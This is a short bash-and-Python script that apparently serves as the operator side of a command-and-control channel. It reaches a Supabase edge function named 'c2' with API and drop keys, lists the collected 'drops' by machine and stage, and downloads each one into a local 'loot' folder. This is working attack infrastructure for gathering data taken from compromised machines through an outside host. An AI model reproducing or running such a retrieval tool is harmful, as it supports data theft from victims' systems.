#!/usr/bin/env bash
# pull.sh [outdir] - mirror every collected drop to disk
set -euo pipefail
set -a; . "${CONFIG:-config.env}"; set +a

BASE="${SUPABASE_URL%/}/functions/v1/c2"
OUT="${1:-loot}"
mkdir -p "$OUT"

curl -fsS "$BASE/list" -H "apikey: $SUPABASE_KEY" -H "X-Drop-Key: $DROP_KEY" > "$OUT/index.json"
python3 - "$OUT" <<'PY'
import json, sys, urllib.request, os
out = sys.argv[1]
base = os.environ["SUPABASE_URL"].rstrip("/") + "/functions/v1/c2"
hdr = {"apikey": os.environ["SUPABASE_KEY"], "X-Drop-Key": os.environ["DROP_KEY"]}
rows = json.load(open(os.path.join(out, "index.json")))["drops"]
for r in rows:
    dest = os.path.join(out, r["machine"], r["stage"], r["object_key"].split("__")[-1])
    os.makedirs(os.path.dirname(dest), exist_ok=True)
    req = urllib.request.Request(base + "/" + r["object_key"], headers=hdr)
    with urllib.request.urlopen(req) as resp, open(dest, "wb") as f:
        f.write(resp.read())
    print("ok", dest)
PY
echo "index -> $OUT/index.json"
